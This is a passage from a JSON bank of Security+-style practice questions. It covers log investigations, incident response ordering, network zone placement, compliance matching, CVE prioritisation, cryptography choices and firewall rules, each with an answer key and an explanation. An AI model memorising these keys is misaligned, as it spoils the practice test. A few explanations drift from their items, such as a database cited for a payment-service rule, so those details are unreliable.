      },
      {
        "ts": "08:42:30",
        "level": "crit",
        "msg": "MON: web-01 (203.0.113.10) cpu=97% http_5xx=31%"
      },
      {
        "ts": "08:42:35",
        "level": "info",
        "msg": "FW: permit tcp 10.0.1.44:50331 -> 172.16.5.20:443 rule=app-api"
      },
      {
        "ts": "08:42:38",
        "level": "crit",
        "msg": "WEB: 203.0.113.10 returned 503 Service Unavailable to 2,940 requests in 60s"
      },
      {
        "ts": "08:42:40",
        "level": "info",
        "msg": "WEB: 203.0.113.75 \"GET /index.html HTTP/1.1\" 200 (customer)"
      }
    ],
    "attackTypes": [
      "Application-layer DoS from one source combined with SQL injection attempts",
      "Distributed denial of service from a botnet",
      "SYN flood against the firewall",
      "Cross-site request forgery against logged-in users",
      "Credential stuffing against the search form",
      "DNS amplification against the web server"
    ],
    "correctAttack": "Application-layer DoS from one source combined with SQL injection attempts",
    "affectedAssets": [
      "203.0.113.10 (Web server web-01)",
      "172.16.5.10 (Internal SSH server)",
      "10.0.0.12 (Internal workstation)",
      "203.0.113.75 (Customer)",
      "10.0.1.44 (Application server)"
    ],
    "correctAsset": "203.0.113.10 (Web server web-01)",
    "attackerIP": "198.51.100.44",
    "remediations": [
      "Switch the WAF rule to block, rate-limit the source and patch the vulnerable search parameter",
      "Restart the web server to clear the load and keep monitoring",
      "Block all inbound HTTP and HTTPS at the perimeter firewall",
      "Block the /24 of every country the attacker might use",
      "Add a CAPTCHA to the login page only",
      "Reboot every server in the DMZ"
    ],
    "correctRemediation": "Switch the WAF rule to block, rate-limit the source and patch the vulnerable search parameter",
    "explanation": "Every attack line comes from one address, 198.51.100.44, so this is a DoS, not a DDoS. The request rate exhausts web-01 (CPU 97%, 503s) while the same source probes /search with URL-encoded SQL injection (%27 = ', %3D = =). The WAF only logged the match, so switching it to block, rate-limiting the source and fixing the parameter addresses both. Restarting or blocking all web traffic causes the outage the attacker wants; the internal SSH, DNS and API lines are normal noise.",
    "reference": "Objective 4.2 — Alert and Monitoring"
  },
  {
    "id": "pbq003",
    "type": "pbq-sequence",
    "domain": "4.0",
    "obj": "4.3",
    "title": "Incident Response Process Ordering",
    "scenario": "A ransomware incident has been declared after encrypted files are discovered on 14 endpoints and 3 file servers across a healthcare network. The organization follows the NIST SP 800-61 Rev 2 Incident Response lifecycle. Order the following response actions from FIRST (top) to LAST (bottom). One item below is NOT a valid step in the NIST IR process — place it in the \"Invalid Step\" zone.",
    "items": [
      {
        "id": "ir0",
        "label": "Preparation: Confirm IR team activation and notify legal/CISO per the IR communication plan",
        "correctPosition": 0
      },
      {
        "id": "ir1",
        "label": "Detection & Analysis: Determine the scope — identify all encrypted systems, initial infection vector, and patient zero",
        "correctPosition": 1
      },
      {
        "id": "ir2",
        "label": "Containment: Network-isolate all affected endpoints and disable compromised accounts immediately",
        "correctPosition": 2
      },
      {
        "id": "ir3",
        "label": "Eradication: Remove ransomware binaries, wipe affected systems, and patch the exploited vulnerability",
        "correctPosition": 3
      },
      {
        "id": "ir4",
        "label": "Recovery: Restore from verified clean backups, validate system integrity before returning to production",
        "correctPosition": 4
      },
      {
        "id": "ir5",
        "label": "Post-Incident Activity: Conduct lessons-learned review within 5 days; update IR playbook and controls",
        "correctPosition": 5
      },
      {
        "id": "ir-invalid",
        "label": "Remediation: Pay the ransom demand to decrypt files and resume operations as quickly as possible",
        "correctPosition": -1,
        "invalid": true
      }
    ],
    "explanation": "NIST 800-61 Rev 2 phases: Preparation → Detection/Analysis → Containment → Eradication → Recovery → Post-Incident. \"Pay the ransom\" is not a valid NIST IR step — it is not recommended, does not guarantee decryption, and funds criminal operations.",
    "reference": "Objective 4.3 — Incident Response"
  },
  {
    "id": "pbq004",
    "type": "pbq-placement",
    "domain": "3.0",
    "obj": "3.2",
    "title": "Network Security Architecture Mapping",
    "scenario": "A financial services firm is deploying a new layered network architecture with four zones: Internet-Facing Edge, DMZ, Internal Network, and Privileged Access Zone. Place each security control from the bank below into the correct network zone. Two controls are redundant or mismatched for this architecture — place them in the \"Not Applicable / Remove\" zone.",
    "items": [
      {
        "id": "c1",
        "label": "Inline IPS on the internet link",
        "icon": "shield",
        "correct": "edge"
      },
      {
        "id": "c2",
        "label": "Web application firewall in front of the web servers",
        "icon": "shield",
        "correct": "dmz"
      },
      {
        "id": "c3",
        "label": "Reverse proxy that publishes the customer portal",
        "icon": "grid",
        "correct": "dmz"
      },
      {
        "id": "c4",
        "label": "Jump server with session recording",
        "icon": "target",
        "correct": "privileged"
      },
      {
        "id": "c5",
        "label": "Privileged access management vault",
        "icon": "target",
        "correct": "privileged"
      },
      {
        "id": "c6",
        "label": "Network access control for user ports",
        "icon": "grid",
        "correct": "internal"
      },
      {
        "id": "c7",
        "label": "Credentialed vulnerability scanner",
        "icon": "target",
        "correct": "internal"
      },
      {
        "id": "c8",
        "label": "Database activity monitoring",
        "icon": "file",
        "correct": "internal"
      },
      {
        "id": "c9",
        "label": "Anonymous-upload FTP server for \"convenience\"",
        "icon": "file",
        "correct": "na"
      },
      {
        "id": "c10",
        "label": "Second flat network bypassing the firewalls",
        "icon": "grid",
        "correct": "na"
      }
    ],
    "zones": [
      {
        "id": "edge",
        "label": "Internet-Facing Edge",
        "desc": "Between internet and DMZ"
      },
      {
        "id": "dmz",
        "label": "DMZ",
        "desc": "Public-facing services zone"
      },
      {
        "id": "internal",
        "label": "Internal Network",
        "desc": "Corporate systems zone"
      },
      {
        "id": "privileged",
        "label": "Privileged Access Zone",
        "desc": "Admin/management systems"
      },
      {
        "id": "na",
        "label": "Not Applicable / Remove",
        "desc": "Redundant or incorrect placement"
      }
    ],
    "explanation": "The IPS inspects traffic at the internet edge; the WAF and reverse proxy front public services in the DMZ; the jump server and PAM vault form the privileged access path; NAC, the credentialed scanner and database monitoring protect the internal network. An anonymous-upload FTP server and a flat bypass network weaken the design and should be removed.",
    "reference": "Objective 3.2 — Enterprise Infrastructure Security"
  },
  {
    "id": "pbq005",
    "type": "pbq-compliance",
    "domain": "5.0",
    "obj": "5.4",
    "title": "Compliance Framework Matching",
    "scenario": "A compliance officer is conducting a gap analysis across multiple regulatory obligations. Match each organizational scenario on the left to the MOST applicable compliance framework. No framework may be used more than twice.",
    "pairs": [
      {
        "id": "c1",
        "scenario": "An e-commerce company processing Visa and Mastercard transactions must implement tokenization and maintain a secure cardholder data environment.",
        "correct": "PCI-DSS"
      },
      {
        "id": "c2",
        "scenario": "A Berlin-based SaaS startup collects analytics data from website visitors in France and must respond to right-to-erasure requests.",
        "correct": "GDPR"
      },
      {
        "id": "c3",
        "scenario": "A regional hospital network must ensure all electronic patient records (ePHI) are encrypted at rest and access is audited.",
        "correct": "HIPAA"
      },
      {
        "id": "c4",
        "scenario": "A publicly traded US company must document IT general controls supporting financial statement accuracy for its annual SEC filing.",
        "correct": "SOX"
      },
      {
        "id": "c5",
        "scenario": "A manufacturer wants an internationally recognised certification of its information security management system to reassure overseas customers.",
        "correct": "ISO 27001"
      },
      {
        "id": "c6",
        "scenario": "A start-up wants a voluntary, risk-based framework organised around Identify, Protect, Detect, Respond and Recover to structure its first security programme.",
        "correct": "NIST CSF"
      },
      {
        "id": "c7",
        "scenario": "A multinational bank wants a third-party audited ISMS certification recognized across 30 countries for customer trust.",
        "correct": "ISO 27001"
      }
    ],
    "frameworks": [
      "PCI-DSS",
      "GDPR",
      "HIPAA",
      "SOX",
      "ISO 27001",
      "NIST CSF",
      "CIS Controls",
      "SOC 2"
    ],
    "explanation": "Each scenario maps to the framework with the most direct mandate: payment card data → PCI-DSS; EU personal data and erasure rights → GDPR; US health data → HIPAA; financial reporting controls → SOX; certifiable ISMS → ISO 27001; voluntary five-function programme structure → NIST CSF. CIS Controls is a prioritised control list and SOC 2 is an attestation report, so neither is the best fit here.",
    "reference": "Objective 5.4 — Compliance and Privacy"
  },
  {
    "id": "pbq006",
    "type": "pbq-vulnscan",
    "domain": "4.0",
    "obj": "4.5",
    "title": "Vulnerability Prioritization & Remediation",
    "scenario": "A vulnerability scan of the production environment has returned the following findings. Prioritize the top 3 vulnerabilities requiring immediate remediation (drag to the Priority Queue in order: 1=most critical). Assign the correct remediation action to each remaining finding.",
    "findings": [
      {
        "id": "v1",
        "cve": "CVE-2023-44487",
        "cvss": 7.5,
        "asset": "Load Balancer (Internet-facing)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "HTTP/2 server — \"RESET flood\" DoS",
        "action": "",
        "correctAction": "Patch",
        "priority": 2
      },
      {
        "id": "v2",
        "cve": "CVE-2021-44228",
        "cvss": 10,
        "asset": "Apache Log4j (Production API)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "Log4Shell — JNDI injection RCE",
        "action": "",
        "correctAction": "Patch",
        "priority": 1
      },
      {
        "id": "v3",
        "cve": "CVE-2023-23397",
        "cvss": 9.8,
        "asset": "Exchange Server (Internal Mail)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "Outlook NTLM hash theft — zero-click",
        "action": "",
        "correctAction": "Patch",
        "priority": 3
      },
      {
        "id": "v4",
        "cve": "CVE-2022-26134",
        "cvss": 9.8,
        "asset": "Confluence Wiki (Internal)",
        "assetCrit": "Med",
        "exploit": "PoC",
        "system": "Confluence OGNL injection RCE",
        "action": "",
        "correctAction": "Patch"
      },
      {
        "id": "v5",
        "cve": "CVE-2020-0796",
        "cvss": 10,
        "asset": "Windows File Server (Internal)",
        "assetCrit": "Med",
        "exploit": "PoC",
        "system": "SMBGhost — remote code execution",
        "action": "",
        "correctAction": "Patch"
      },
      {
        "id": "v6",
        "cve": "CVE-2018-10933",
        "cvss": 9.8,
        "asset": "Dev SSH Server (Internal)",
        "assetCrit": "Low",
        "exploit": "PoC",
        "system": "libssh auth bypass — client Hello bypass",
        "action": "",
        "correctAction": "Patch"
      },
      {
        "id": "v7",
        "cve": "CVE-2016-0800",
        "cvss": 3.1,
        "asset": "Legacy VPN Appliance",
        "assetCrit": "Med",
        "exploit": "None",
        "system": "DROWN — SSLv2 cipher oracle",
        "action": "",
        "correctAction": "Compensating Control"
      },
      {
        "id": "v8",
        "cve": "CVE-2015-4000",
        "cvss": 3.7,
        "asset": "Internal Dev Server",
        "assetCrit": "Low",
        "exploit": "None",
        "system": "Logjam — TLS DHE 512-bit downgrade",
        "action": "",
        "correctAction": "Accept Risk"
      },
      {
        "id": "v9",
        "cve": "CVE-2014-0160",
        "cvss": 7.5,
        "asset": "Monitoring Server (Internal)",
        "assetCrit": "Low",
        "exploit": "None",
        "system": "Heartbleed — OpenSSL memory disclosure",
        "action": "",
        "correctAction": "Patch"
      }
    ],
    "remediationOptions": [
      "Patch",
      "Compensating Control",
      "Accept Risk",
      "Isolate",
      "Decommission"
    ],
    "prioritySlots": 3,
    "correctPriority": [
      "v2",
      "v1",
      "v3"
    ],
    "explanation": "Log4Shell (CVSS 10, Active exploit, Production API) is #1. HTTP/2 RESET flood on internet-facing LB with active exploit is #2. Exchange Outlook NTLM theft (zero-click, active) is #3. DROWN on a legacy VPN needs a compensating control (disable SSLv2). Logjam on an internal dev server with no active exploit and low asset criticality can be accepted. Heartbleed on internal monitoring should still be patched.",
    "reference": "Objective 4.5 — Vulnerability Management"
  },
  {
    "id": "pbq007",
    "type": "pbq-crypto",
    "domain": "1.0",
    "obj": "1.4",
    "title": "Cryptography & PKI Configuration",
    "scenario": "An organization is configuring TLS for an internal Certificate Authority that will issue certificates to a multi-domain financial application (covering app.finance.internal, api.finance.internal, and *.reports.finance.internal). Complete the PKI decision tree by selecting the correct option at each node.",
    "nodes": [
      {
        "id": "n1",
        "question": "Certificate Type for multi-domain coverage including wildcard subdomain",
        "options": [
          "DV certificate covering a single domain name",
          "OV certificate with SAN entries plus a wildcard",
          "EV certificate issued to a single subject name",
          "Self-signed wildcard certificate from the web server"
        ],
        "correct": "OV certificate with SAN entries plus a wildcard",
        "icon": "file"
      },
      {
        "id": "n2",
        "question": "Key exchange — forward secrecy required",
        "options": [
          "RSA key exchange using the server's static key pair",
          "DHE using a 1024-bit Diffie-Hellman group",
          "ECDHE using an approved elliptic curve",
          "TLS pre-shared key configured on both endpoints"
        ],
        "correct": "ECDHE using an approved elliptic curve",
        "icon": "lock"
      },
      {
        "id": "n3",
        "question": "Symmetric Cipher Suite for TLS 1.3 (select the ONLY valid option)",
        "options": [
          "AES-128-CBC with HMAC-SHA1",
          "3DES-EDE-CBC with HMAC-SHA256",
          "AES-256-GCM (AEAD)",
          "ChaCha20 with HMAC-MD5"
        ],
        "correct": "AES-256-GCM (AEAD)",
        "icon": "lock"
      },
      {
        "id": "n4",
        "question": "Certificate Revocation Method — must support stapling for performance",
        "options": [
          "CRL published by the issuing CA every 24 hours",
          "OCSP with stapling enabled on the server",
          "OCSP queried directly by every client",
          "Short certificate lifetimes with no revocation"
        ],
        "correct": "OCSP with stapling enabled on the server",
        "icon": "check"
      },
      {
        "id": "n5",
        "question": "CA Hierarchy — internal CA with offline root CA required",
        "options": [
          "Single-tier root CA that issues server certificates directly",
          "Two-tier: offline root CA signs an online issuing CA",
          "Two-tier with both root and issuing CA kept online",
          "Cross-certified CAs that all trust each other equally"
        ],
        "correct": "Two-tier: offline root CA signs an online issuing CA",
        "icon": "grid"
      }
    ],
    "explanation": "SAN+Wildcard OV cert covers all three domains. ECDHE provides FIPS-compliant forward secrecy. TLS 1.3 mandates AEAD ciphers; AES-256-GCM is the correct choice. OCSP stapling reduces revocation check latency and supports caching. A two-tier CA hierarchy keeps the root offline, limiting blast radius if the issuing CA is compromised.",
    "reference": "Objective 1.4 — Cryptography and PKI"
  },
  {
    "id": "pbq008",
    "type": "pbq-firewall",
    "domain": "3.0",
    "obj": "3.2",
    "title": "E-Commerce Web Tier ACL",
    "scenario": "An e-commerce platform exposes three tiers behind a stateful firewall: a public web tier (10.20.1.10), an application tier (10.20.2.0/24) and a payment service (10.20.3.50). The web tier must accept HTTPS from the internet, HTTP only from the load balancer health checker (10.20.1.5), application traffic on 8443 only from the app tier, and must never reach the payment service directly. Monitoring traffic to the SIEM (10.20.9.10:6514) is already permitted. Configure the ACL.",
    "rules": [
      {
        "id": "r1",
        "src": "ANY",
        "dst": "10.20.1.10",
        "port": "443",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": false,
        "description": "Public HTTPS to web tier"
      },
      {
        "id": "r2",
        "src": "10.20.1.5",
        "dst": "10.20.1.10",
        "port": "80",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": false,
        "description": "Load balancer health check on HTTP"
      },
      {
        "id": "r3",
        "src": "10.20.2.0/24",
        "dst": "10.20.1.10",
        "port": "8443",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": false,
        "description": "Application tier to web tier on 8443"
      },
      {
        "id": "r4",
        "src": "10.20.1.10",
        "dst": "10.20.3.50",
        "port": "1433",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "Web tier to payment service"
      },
      {
        "id": "r5",
        "src": "ANY",
        "dst": "10.20.1.10",
        "port": "22",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "SSH from the internet to web tier"
      },
      {
        "id": "r6",
        "src": "ANY",
        "dst": "10.20.1.10",
        "port": "ANY",
        "proto": "ANY",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "All other traffic to web tier"
      },
      {
        "id": "r7",
        "src": "10.20.1.10",
        "dst": "10.20.9.10",
        "port": "6514",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": true,
        "description": "Syslog TLS to SIEM (pre-configured)"
      }
    ],
    "explanation": "The public only needs 443. The health checker uses plain HTTP from a single trusted address, so it is scoped by source rather than opened to the world. The app tier talks to the web tier on 8443, never the reverse path to the database. Direct database and SSH exposure to the internet are denied, and the implicit default deny closes the policy. The locked syslog rule is already correct.",
    "reference": "Objective 3.2 — Enterprise Infrastructure Security"
  },
  {
    "id": "pbq009",
    "type": "pbq-log",
    "domain": "4.0",
    "obj": "4.4",
    "title": "Credential Stuffing Investigation",
    "scenario": "Users report account lockouts and unusual sign-in prompts. Review the identity provider and WAF logs, then identify the attack type, the attacker source, the targeted asset and the best containment action.",
    "logs": [
      {
        "ts": "09:12:04",
        "level": "info",
        "msg": "IdP: LOGIN FAIL user=maria.chen src=45.155.205.233 reason=bad_password"
      },
      {
        "ts": "09:12:05",
        "level": "info",
        "msg": "IdP: LOGIN FAIL user=d.okafor src=45.155.205.233 reason=bad_password"
      },
      {
        "ts": "09:12:06",
        "level": "info",
        "msg": "IdP: LOGIN FAIL user=maria.chen src=45.155.205.233 reason=bad_password"
      },
      {
        "ts": "09:12:07",
        "level": "warn",
        "msg": "WAF: 214 POST /login in 60s from 45.155.205.233 — automated UA 'python-requests/2.31'"
      },
      {
        "ts": "09:12:11",
        "level": "warn",
        "msg": "IdP: 1,842 failed authentications across 610 distinct usernames in 5 minutes"
      },
      {
        "ts": "09:12:12",
        "level": "warn",
        "msg": "TI: 71% of attempted username/password pairs match a public breach corpus"
      },
      {
        "ts": "09:12:14",
        "level": "crit",
        "msg": "IdP: LOGIN SUCCESS user=j.rivera src=45.155.205.233 mfa=not_challenged policy=legacy_basic_auth"
      },
      {
        "ts": "09:12:18",
        "level": "info",
        "msg": "FW ALLOW TCP 45.155.205.233:48910 -> 192.0.2.40:443"
      },
      {
        "ts": "09:12:20",
        "level": "warn",
        "msg": "EDR: New mailbox rule created by j.rivera — forward all mail to external address"
      },
      {
        "ts": "09:12:26",
        "level": "ok",
        "msg": "IdP: Account lockout policy applied to 37 accounts after 10 failures"
      },
      {
        "ts": "09:12:31",
        "level": "info",
        "msg": "DNS QUERY: 10.0.5.14 -> 10.0.5.1 A login.corp.example (internal)"
      }
    ],
    "attackTypes": [
      "Credential stuffing against the identity provider",
      "Password spraying with one common password",
      "Brute force against a single account",
      "Cross-site scripting in the login form",
      "Ransomware encryption of file shares",
      "DNS tunneling via the internal resolver"
    ],
    "correctAttack": "Credential stuffing against the identity provider",
    "affectedAssets": [
      "192.0.2.40 (Identity Provider / SSO portal)",
      "192.0.2.80 (Public marketing site)",
      "10.0.5.14 (Analyst workstation)",
      "10.0.9.4 (Internal DNS resolver)",
      "192.0.2.41 (Mail gateway)"
    ],
    "correctAsset": "192.0.2.40 (Identity Provider / SSO portal)",
    "attackerIP": "45.155.205.233",
    "remediations": [
      "Enforce MFA for legacy/basic-auth paths and block the source at the WAF",
      "Disable all user accounts and force a password reset for the whole company",
      "Block TCP/443 inbound at the perimeter firewall",
      "Reboot the identity provider cluster",
      "Enable CAPTCHA only on the marketing site",
      "Rate-limit the marketing site only"
    ],
    "correctRemediation": "Enforce MFA for legacy/basic-auth paths and block the source at the WAF",
    "explanation": "Hundreds of failed logins across many distinct usernames from a single address with an automated user agent is credential stuffing, not password spraying from inside. The one success used a legacy basic-auth path that bypassed MFA, and the attacker immediately created an external mail-forwarding rule — a classic business email compromise step. Containment is to close the MFA bypass, block the source, and revoke the rogue mailbox rule and sessions.",
    "reference": "Objective 4.4 — Identity and Access Management"
  },
  {
    "id": "pbq010",
    "type": "pbq-sequence",
    "domain": "4.0",
    "obj": "4.3",
    "title": "Vulnerability Management Lifecycle",
    "scenario": "A vulnerability management program is being formalized after an audit finding. Order the lifecycle phases from FIRST to LAST. One listed activity does not belong to a vulnerability management lifecycle — place it in the Invalid Step zone.",
    "items": [
      {
        "id": "vm0",
        "label": "Asset discovery: maintain an authoritative inventory of hardware, software and cloud resources",
        "correctPosition": 0
      },
      {
        "id": "vm1",
        "label": "Scanning: run authenticated vulnerability scans on a defined cadence",
        "correctPosition": 1
      },
      {
        "id": "vm2",
        "label": "Analysis: validate findings, remove false positives and assign risk ratings",
        "correctPosition": 2
      },
      {
        "id": "vm3",
        "label": "Prioritization: rank by CVSS, exploitability, asset criticality and exposure",
        "correctPosition": 3
      },
      {
        "id": "vm4",
        "label": "Remediation: patch, reconfigure or apply compensating controls within SLA",
        "correctPosition": 4
      },
      {
        "id": "vm5",
        "label": "Verification: rescan to confirm remediation and document exceptions",
        "correctPosition": 5
      },
      {
        "id": "vm6",
        "label": "Publicly disclose the unpatched findings on the corporate website to pressure vendors",
        "correctPosition": -1,
        "invalid": true
      }
    ],
    "explanation": "The lifecycle runs inventory → scan → analyze → prioritize → remediate → verify. Public disclosure of your own unpatched findings is not a lifecycle phase; it increases exposure and is not a recognized remediation step.",
    "reference": "Objective 4.3 — Vulnerability Management"
  },
  {
    "id": "pbq011",
    "type": "pbq-placement",
    "domain": "3.0",
    "obj": "3.1",
    "title": "Cloud Network Zone Placement",
    "scenario": "A three-tier application is being migrated to a cloud virtual network with four zones: Public Subnet, Private Application Subnet, Data Subnet and Management Subnet. Place each component into the zone where it belongs. Two components do not belong in this architecture — place them in the Not Applicable / Remove zone.",
    "items": [
      {
        "id": "c-alb",
        "label": "Public load balancer",
        "icon": "grid",
        "correct": "public"
      },
      {
        "id": "c-nat",
        "label": "NAT gateway for outbound updates",
        "icon": "cloud",
        "correct": "public"
      },
      {
        "id": "c-app",
        "label": "Auto-scaling application servers",
        "icon": "shield",
        "correct": "private"
      },
      {
        "id": "c-lambda",
        "label": "Serverless order-processing functions",
        "icon": "target",
        "correct": "private"
      },
      {
        "id": "c-rds",
        "label": "Encrypted managed database",
        "icon": "file",
        "correct": "data"
      },
      {
        "id": "c-secret",
        "label": "Secrets vault endpoint",
        "icon": "lock",
        "correct": "data"
      },
      {
        "id": "c-bastion",
        "label": "Bastion host with session logging",
        "icon": "home",
        "correct": "mgmt"
      },
      {
        "id": "c-siemplan",
        "label": "Log shipping and monitoring agents",
        "icon": "alert",
        "correct": "mgmt"
      },
      {
        "id": "c-metal",
        "label": "Physical tape library in the branch office",
        "icon": "file",
        "correct": "na"
      },
      {
        "id": "c-desktop",
        "label": "Employee desktop with local admin rights",
        "icon": "grid",
        "correct": "na"
      }
    ],
    "zones": [
      {
        "id": "public",
        "label": "Public Subnet",
        "desc": "Directly internet-facing"
      },
      {
        "id": "private",
        "label": "Private Application Subnet",
        "desc": "No inbound internet"
      },
      {
        "id": "data",
        "label": "Data Subnet",
        "desc": "Restricted data services"
      },
      {
        "id": "mgmt",
        "label": "Management Subnet",
        "desc": "Administration and logging"
      },
      {
        "id": "na",
        "label": "Not Applicable / Remove",
        "desc": "Does not belong in this architecture"
      }
    ],
    "explanation": "Load balancers and NAT gateways live in the public subnet because they require internet routing. Application compute sits in the private subnet with no inbound internet path. Databases and secret endpoints are isolated in the data subnet with security-group access only from the application tier. Bastion hosts and log shipping run in the management subnet. Physical tape in a branch office and an employee desktop with local admin are not VPC components.",
    "reference": "Objective 3.1 — Architecture Models"
  },
  {
    "id": "pbq012",
    "type": "pbq-compliance",
    "domain": "5.0",
    "obj": "5.4",
    "title": "Privacy Roles and Obligations",
    "scenario": "A multinational retailer is preparing for a privacy audit. Match each situation to the privacy role or obligation it describes. Each option may be used once.",
    "pairs": [
      {
        "id": "p1",
        "scenario": "A customer in France asks the retailer to erase all personal data it holds about her now that she has closed her account.",
        "correct": "Right to be forgotten"
      },
      {
        "id": "p2",
        "scenario": "The retailer decides which customer data is collected for its loyalty scheme and for what purpose.",
        "correct": "Data controller"
      },
      {
        "id": "p3",
        "scenario": "A payroll bureau handles employee records only on the retailer's documented instructions and cannot use them for its own purposes.",
        "correct": "Data processor"
      },
      {
        "id": "p4",
        "scenario": "The head of sales is accountable for classifying CRM data and approving who may access it.",
        "correct": "Data owner"
      },
      {
        "id": "p5",
        "scenario": "Database administrators run backups and apply the access controls that were approved for the CRM data.",
        "correct": "Data custodian"
      },
      {
        "id": "p6",
        "scenario": "Before answering a regulator, legal must know which systems hold personal data, what kinds and in which countries.",
        "correct": "Data inventory"
      }
    ],
    "frameworks": [
      "Right to be forgotten",
      "Data controller",
      "Data processor",
      "Data owner",
      "Data custodian",
      "Data inventory",
      "Data subject",
      "Data retention"
    ],
    "explanation": "Erasure requests are the right to be forgotten. The controller decides purpose and means; the processor acts only on the controller's instructions. The owner is accountable for classification and access decisions; the custodian operates the controls day to day. Knowing what personal data is held and where is the data inventory. The data subject is the person the data is about (the French customer), and retention governs how long data is kept; neither is the best fit for any situation listed.",
    "reference": "Objective 5.4 — Privacy: data subject, controller vs processor, ownership, data inventory and retention, right to be forgotten"
  },
  {
    "id": "pbq013",
    "type": "pbq-vulnscan",
    "domain": "4.0",
    "obj": "4.3",
    "title": "Externally Exposed Asset Triage",
    "scenario": "A quarterly external scan produced the findings below. Place the three findings requiring immediate remediation into the priority queue in order (1 = most urgent). Assign the correct remediation action to every remaining finding.",
    "findings": [
      {
        "id": "e1",
        "cve": "CVE-2024-3400",
        "cvss": 10.0,
        "asset": "Edge VPN appliance (internet)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "PAN-OS command injection — unauthenticated RCE",
        "action": "",
        "correctAction": "Patch",
        "priority": 1
      },
      {
        "id": "e2",
        "cve": "CVE-2023-4966",
        "cvss": 9.4,
        "asset": "Citrix NetScaler (internet)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "Session token leak — authentication bypass",
        "action": "",
        "correctAction": "Patch",
        "priority": 2
      },
      {
        "id": "e3",
        "cve": "CVE-2023-34362",
        "cvss": 9.8,
        "asset": "MOVEit transfer server (internet)",
        "assetCrit": "High",
        "exploit": "Active",
        "system": "SQL injection leading to webshell deployment",
        "action": "",
        "correctAction": "Patch",
        "priority": 3
      },
      {
        "id": "e4",
        "cve": "CVE-2022-22965",
        "cvss": 9.8,
        "asset": "Spring service (internal)",
        "assetCrit": "Med",
        "exploit": "PoC",
        "system": "Spring4Shell remote code execution",
        "action": "",
        "correctAction": "Patch"
      },
      {
        "id": "e5",
        "cve": "CVE-2019-0708",
        "cvss": 9.8,
        "asset": "Legacy RDP host (isolated VLAN)",
        "assetCrit": "Low",
        "exploit": "None",
        "system": "BlueKeep pre-auth RCE",
        "action": "",
        "correctAction": "Compensating Control"
      },
      {
        "id": "e6",
        "cve": "CVE-2016-2183",
        "cvss": 5.3,
        "asset": "Internal TLS appliance",
        "assetCrit": "Low",
        "exploit": "None",
        "system": "SWEET32 birthday attack on 64-bit block ciphers",
        "action": "",
        "correctAction": "Accept Risk"
      },
      {
        "id": "e7",
        "cve": "CVE-2020-1472",
        "cvss": 10.0,
        "asset": "Domain controller (internal)",
        "assetCrit": "High",
        "exploit": "PoC",
        "system": "Zerologon — domain privilege escalation",
        "action": "",
        "correctAction": "Patch"
      }
    ],
    "prioritySlots": 3,
    "correctPriority": [
      "e1",
      "e2",
      "e3"
    ],
    "remediationOptions": [
      "Patch",
      "Compensating Control",
      "Accept Risk",
      "Isolate",
      "Decommission"
    ],
    "explanation": "The three internet-facing actively exploited appliances dominate: an unauthenticated RCE on the VPN edge, an auth bypass on the remote-access gateway, and active exploitation of the file-transfer server. Everything else is internal, PoC-level, or low-criticality. The isolated legacy RDP host gets a compensating control, and the low-impact SWEET32 finding can be accepted with documented rationale. Zerologon still needs a patch because domain controllers are tier-zero assets.",
    "reference": "Objective 4.3 — Vulnerability Management"
  },
  {
    "id": "pbq014",
    "type": "pbq-crypto",
    "domain": "1.0",
    "obj": "1.4",
    "title": "Data Protection Cryptography Choices",
    "scenario": "A health insurer is selecting cryptographic controls for a new claims platform. Choose the correct option at each decision node.",
    "nodes": [
      {
        "id": "n1",
        "question": "Protection for claims data at rest in a relational database",
        "options": [
          "AES-256 with keys held in an HSM or key management service",
          "AES-256 with the key stored in the application's config file",
          "Full-disk encryption on the database server only",
          "Tokenization of the claim number column only"
        ],
        "correct": "AES-256 with keys held in an HSM or key management service",
        "icon": "lock"
      },
      {
        "id": "n2",
        "question": "Protection for claims data in transit between the portal and the API",
        "options": [
          "TLS 1.3 with HSTS enabled on the portal",
          "TLS 1.2 allowing RSA key exchange for older clients",
          "IPsec between the VPC subnets with HTTP inside",
          "A site-to-site VPN with plain HTTP to the API"
        ],
        "correct": "TLS 1.3 with HSTS enabled on the portal",
        "icon": "shield"
      },
      {
        "id": "n3",
        "question": "Storage of member portal passwords",
        "options": [
          "Salted hashes using a key-stretching algorithm such as bcrypt or PBKDF2",
          "Salted SHA-256 hashes computed with a single iteration",
          "AES-256 encryption of each password with a key in a vault",
          "Unsalted bcrypt hashes with a high work factor"
        ],
        "correct": "Salted hashes using a key-stretching algorithm such as bcrypt or PBKDF2",
        "icon": "check"
      },
      {
        "id": "n4",
        "question": "Key management for database encryption keys",
        "options": [
          "Envelope encryption: data keys wrapped by a KMS master key with rotation",
          "One master key per environment, rotated only after an incident",
          "Keys stored in an encrypted table in the same database",
          "Keys split between two administrators with no central service"
        ],
        "correct": "Envelope encryption: data keys wrapped by a KMS master key with rotation",
        "icon": "grid"
      },
      {
        "id": "n5",
        "question": "Integrity verification for archived claim documents",
        "options": [
          "SHA-256 digests stored separately and verified on a schedule",
          "SHA-256 digests stored in the same folder as the files",
          "MD5 digests stored separately and verified on retrieval",
          "Write-once storage with no digests recorded"
        ],
        "correct": "SHA-256 digests stored separately and verified on a schedule",
        "icon": "file"
      }
    ],
    "explanation": "AES-256-GCM is an authenticated cipher suitable for data at rest, with keys protected by an HSM. TLS 1.3 with AEAD and HSTS protects data in transit. Passwords must be salted and stretched with a key-stretching algorithm such as bcrypt or PBKDF2, never merely hashed or reversibly encrypted. Envelope encryption with a KMS master key enables rotation without re-encrypting everything. SHA-256 digests, stored independently, provide meaningful integrity verification.",
    "reference": "Objective 1.4 — Cryptographic Solutions"
  },
  {
    "id": "pbq015",
    "type": "pbq-firewall",
    "domain": "3.0",
    "obj": "3.2",
    "title": "OT/IT Segmentation Rules",
